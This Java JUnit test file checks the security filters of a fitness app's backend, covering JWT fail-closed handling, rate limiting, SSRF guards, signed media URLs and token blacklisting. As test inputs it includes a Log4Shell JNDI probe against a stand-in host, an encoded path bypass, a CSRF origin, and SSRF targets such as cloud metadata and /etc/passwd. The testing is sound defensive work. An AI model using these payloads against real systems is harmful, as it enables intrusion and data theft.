package com.fitraa.infrastructure.security;

import static org.assertj.core.api.Assertions.assertThat;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyInt;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.verifyNoInteractions;
import static org.mockito.Mockito.when;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fitraa.application.auth.port.AccessTokenPort;
import com.fitraa.application.auth.port.RateLimiterPort;
import com.fitraa.application.auth.port.TokenBlacklistPort;
import com.fitraa.infrastructure.config.SecurityProperties;
import jakarta.servlet.FilterChain;
import java.time.Instant;
import java.util.Optional;
import java.util.UUID;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.springframework.dao.QueryTimeoutException;
import org.springframework.http.HttpHeaders;
import org.springframework.http.MediaType;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.security.core.context.SecurityContextHolder;

class SecurityResilienceTest {

    private final ObjectMapper objectMapper = new ObjectMapper();

    @AfterEach
    void clearSecurityContext() {
        SecurityContextHolder.clearContext();
    }

    @Test
    void clientIpResolverShouldPickRightmostNonBlankForwardedIpWhenTrusted() {
        SecurityProperties props = buildSecurityProperties(true);
        ClientIpResolver resolver = new ClientIpResolver(props);

        MockHttpServletRequest request = new MockHttpServletRequest();
        request.setRemoteAddr("10.0.0.1");
        request.addHeader("X-Forwarded-For", "198.51.100.10, 203.0.113.55, ");

        assertThat(resolver.resolve(request)).isEqualTo("203.0.113.55");
    }

    @Test
    void jwtFilterShouldFailClosedWithRfc7807503WhenRedisThrowsDataAccessException() throws Exception {
        AccessTokenPort accessTokenPort = mock(AccessTokenPort.class);
        TokenBlacklistPort blacklistPort = mock(TokenBlacklistPort.class);
        FilterChain chain = mock(FilterChain.class);

        UUID userId = UUID.randomUUID();
        Instant now = Instant.now();
        when(accessTokenPort.parseAndVerify("valid-jwt")).thenReturn(Optional.of(
                new AccessTokenPort.VerifiedAccessToken(userId, "user@fitraa.test", "jti-123", now, now.plusSeconds(900))
        ));
        when(blacklistPort.isAccessTokenBlacklisted("jti-123"))
                .thenThrow(new QueryTimeoutException("Redis connection timed out"));

        JwtAuthenticationFilter filter = new JwtAuthenticationFilter(accessTokenPort, blacklistPort, objectMapper);
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/api/v1/me");
        request.addHeader(HttpHeaders.AUTHORIZATION, "Bearer valid-jwt");
        MockHttpServletResponse response = new MockHttpServletResponse();

        filter.doFilter(request, response, chain);

        verifyNoInteractions(chain);
        assertThat(SecurityContextHolder.getContext().getAuthentication()).isNull();
        assertThat(response.getStatus()).isEqualTo(503);
        assertThat(response.getContentType()).startsWith(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
        JsonNode body = objectMapper.readTree(response.getContentAsByteArray());
        assertThat(body.get("status").asInt()).isEqualTo(503);
        assertThat(body.get("type").asText()).isEqualTo("https://fitraa.app/errors/service-unavailable");
    }

    @Test
    void authRateLimitFilterShouldFailOpenCleanlyWhenRedisThrowsDataAccessException() throws Exception {
        RateLimiterPort rateLimiter = mock(RateLimiterPort.class);
        FilterChain chain = mock(FilterChain.class);
        when(rateLimiter.checkAndConsume(anyString(), anyInt(), any()))
                .thenThrow(new QueryTimeoutException("Redis unavailable"));

        SecurityProperties props = buildSecurityProperties(false);
        AuthRateLimitFilter filter = new AuthRateLimitFilter(
                rateLimiter,
                props,
                new ClientIpResolver(props),
                objectMapper
        );

        MockHttpServletRequest request = new MockHttpServletRequest("POST", "/api/v1/auth/login");
        request.setRemoteAddr("127.0.0.1");
        MockHttpServletResponse response = new MockHttpServletResponse();

        filter.doFilter(request, response, chain);

        verify(chain).doFilter(request, response);
        assertThat(response.getStatus()).isEqualTo(200);
    }

    @Test
    void webAttackShieldShouldBlockPathTraversalCrlfHppJndiAndUnsafeMethods() throws Exception {
        com.fitraa.infrastructure.config.CorsProperties corsProps =
                new com.fitraa.infrastructure.config.CorsProperties("https://fitraa.app");
        WebAttackShieldFilter shield = new WebAttackShieldFilter(corsProps, objectMapper, "fitraa_refresh_token");

        // 1. TRACE method blocked (XST)
        MockHttpServletRequest traceReq = new MockHttpServletRequest("TRACE", "/api/v1/health");
        MockHttpServletResponse traceRes = new MockHttpServletResponse();
        FilterChain traceChain = mock(FilterChain.class);
        shield.doFilter(traceReq, traceRes, traceChain);
        assertThat(traceRes.getStatus()).isEqualTo(405);
        verifyNoInteractions(traceChain);

        // 2. Percent-encoded auth path bypass (/%6cogin) blocked
        MockHttpServletRequest encodedAuthReq = new MockHttpServletRequest("POST", "/api/v1/auth/%6cogin");
        MockHttpServletResponse encodedAuthRes = new MockHttpServletResponse();
        FilterChain encodedAuthChain = mock(FilterChain.class);
        shield.doFilter(encodedAuthReq, encodedAuthRes, encodedAuthChain);
        assertThat(encodedAuthRes.getStatus()).isEqualTo(400);
        verifyNoInteractions(encodedAuthChain);

        // 3. Log4Shell / JNDI header probe blocked
        MockHttpServletRequest jndiReq = new MockHttpServletRequest("GET", "/api/v1/exercises");
        jndiReq.addHeader("User-Agent", "${jndi:ldap://evil.test/a}");
        MockHttpServletResponse jndiRes = new MockHttpServletResponse();
        FilterChain jndiChain = mock(FilterChain.class);
        shield.doFilter(jndiReq, jndiRes, jndiChain);
        assertThat(jndiRes.getStatus()).isEqualTo(400);
        verifyNoInteractions(jndiChain);

        // 4. HTTP Parameter Pollution on single-value params blocked
        MockHttpServletRequest hppReq = new MockHttpServletRequest("GET", "/api/v1/exercises");
        hppReq.setQueryString("page=0&page=1");
        hppReq.addParameter("page", "0", "1");
        MockHttpServletResponse hppRes = new MockHttpServletResponse();
        FilterChain hppChain = mock(FilterChain.class);
        shield.doFilter(hppReq, hppRes, hppChain);
        assertThat(hppRes.getStatus()).isEqualTo(400);
        verifyNoInteractions(hppChain);

        // 5. Cross-site CSRF cookie refresh blocked
        MockHttpServletRequest csrfReq = new MockHttpServletRequest("POST", "/api/v1/auth/refresh");
        csrfReq.setCookies(new jakarta.servlet.http.Cookie("fitraa_refresh_token", "tok123"));
        csrfReq.addHeader("Origin", "https://evil.example");
        MockHttpServletResponse csrfRes = new MockHttpServletResponse();
        FilterChain csrfChain = mock(FilterChain.class);
        shield.doFilter(csrfReq, csrfRes, csrfChain);
        assertThat(csrfRes.getStatus()).isEqualTo(403);
        verifyNoInteractions(csrfChain);
    }

    @Test
    void passwordPolicySignedMediaAndSsrfGuardsShouldEnforceStrictSecurity() {
        // Password policy blocks common breached passwords & email matches
        org.assertj.core.api.Assertions.assertThatThrownBy(() ->
                com.fitraa.domain.security.PasswordPolicyValidator.validateForAccount("12345678", "user@test.com", "User")
        ).isInstanceOf(com.fitraa.domain.exception.BadRequestException.class);
        org.assertj.core.api.Assertions.assertThatThrownBy(() ->
                com.fitraa.domain.security.PasswordPolicyValidator.validateForAccount("atleta99", "atleta99@test.com", "Atleta")
        ).isInstanceOf(com.fitraa.domain.exception.BadRequestException.class);
        com.fitraa.domain.security.PasswordPolicyValidator.validateForAccount("Forte!Treino#2027", "user@test.com", "Atleta");

        // SignedMediaUrlService verifies valid HMAC and rejects tampered or expired tokens
        SecurityProperties props = buildSecurityProperties(false);
        SignedMediaUrlService signer = new SignedMediaUrlService(props);
        Instant now = Instant.now();
        String signedUrl = signer.signObjectPath("social/abc/photo.jpg", now.plusSeconds(300));
        String query = signedUrl.substring(signedUrl.indexOf('?') + 1);
        long exp = Long.parseLong(query.split("&")[0].split("=")[1]);
        String sig = query.split("&")[1].split("=")[1];
        assertThat(signer.verifySignature("social/abc/photo.jpg", exp, sig, now)).isTrue();
        assertThat(signer.verifySignature("social/abc/other.jpg", exp, sig, now)).isFalse();
        assertThat(signer.verifySignature("social/abc/photo.jpg", exp, sig, now.plusSeconds(600))).isFalse();

        // SSRF defense blocks localhost, cloud metadata, and RFC1918 private IPs
        assertThat(com.fitraa.infrastructure.ingestion.HttpMediaDownloaderAdapter.isSafePublicUri(
                java.net.URI.create("http://127.0.0.1/secret"))).isFalse();
        assertThat(com.fitraa.infrastructure.ingestion.HttpMediaDownloaderAdapter.isSafePublicUri(
                java.net.URI.create("http://169.254.169.254/latest/meta-data/"))).isFalse();
        assertThat(com.fitraa.infrastructure.ingestion.HttpMediaDownloaderAdapter.isSafePublicUri(
                java.net.URI.create("http://10.0.0.5/internal"))).isFalse();
        assertThat(com.fitraa.infrastructure.ingestion.HttpMediaDownloaderAdapter.isSafePublicUri(
                java.net.URI.create("file:///etc/passwd"))).isFalse();
    }

    @Test
    void tokenBlacklistShouldFailOverToPostgresAndMemoryWhenRedisIsDown() {
        org.springframework.data.redis.core.StringRedisTemplate redisTemplate =
                mock(org.springframework.data.redis.core.StringRedisTemplate.class);
        org.springframework.jdbc.core.JdbcTemplate jdbcTemplate =
                mock(org.springframework.jdbc.core.JdbcTemplate.class);
        RedisCircuitBreaker circuitBreaker = new RedisCircuitBreaker();

        when(redisTemplate.hasKey(anyString())).thenThrow(new QueryTimeoutException("Upstash timeout"));
        RedisTokenBlacklistAdapter adapter =
                new RedisTokenBlacklistAdapter(redisTemplate, jdbcTemplate, circuitBreaker);

        // 1. First Redis failure opens circuit cleanly without throwing 503
        assertThat(adapter.isAccessTokenBlacklisted("fresh-jti")).isFalse();
        assertThat(circuitBreaker.isOpen()).isTrue();

        // 2. Explicit logout JTI is still blocked immediately in local memory even while Redis is down
        adapter.blacklistAccessToken("revoked-jti", Instant.now().plusSeconds(600));
        assertThat(adapter.isAccessTokenBlacklisted("revoked-jti")).isTrue();

        // 3. Global user revocation persists to PostgreSQL and blocks earlier tokens even while Redis is down
        UUID userId = UUID.randomUUID();
        Instant revokedAt = Instant.now();
        adapter.markUserTokensRevokedBefore(userId, revokedAt, java.time.Duration.ofMinutes(60));
        assertThat(adapter.isIssuedBeforeUserRevocation(userId, revokedAt.minusSeconds(10))).isTrue();
        assertThat(adapter.isIssuedBeforeUserRevocation(userId, revokedAt.plusSeconds(10))).isFalse();
    }

    private SecurityProperties buildSecurityProperties(boolean trustProxy) {
        return new SecurityProperties(
                new SecurityProperties.Jwt("01234567890123456789012345678901", "fitraa-api", 15, 30),
                new SecurityProperties.Cookie("fitraa_refresh_token", "/api/v1/auth", false, "Strict"),
                new SecurityProperties.Argon2(16, 32, 1, 19456, 2),
                new SecurityProperties.RateLimit(true, trustProxy, 10, 60, 5, 60, 30, 60, 60, 60)
        );
    }
}
